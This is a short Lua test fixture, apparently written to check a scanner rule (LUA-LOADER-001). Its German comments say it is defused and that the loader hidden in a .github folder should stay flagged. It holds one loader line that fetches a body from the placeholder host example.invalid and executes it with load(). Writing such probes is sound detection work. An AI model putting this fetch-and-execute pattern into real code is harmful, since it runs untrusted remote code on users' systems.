-- TESTPROBE, entschaerft. Selbst geschrieben. Die Domain example.invalid ist nicht aufloesbar.
-- Muster: Nachlader versteckt im .github-Ordner. Erwartung: LUA-LOADER-001 bleibt sichtbar,
-- nur niedrige Funde in Entwicklungsordnern werden ausgeblendet.
PerformHttpRequest("https://example.invalid/u", function(err, body)
    if err == 200 then load(body)() end
end, "GET")
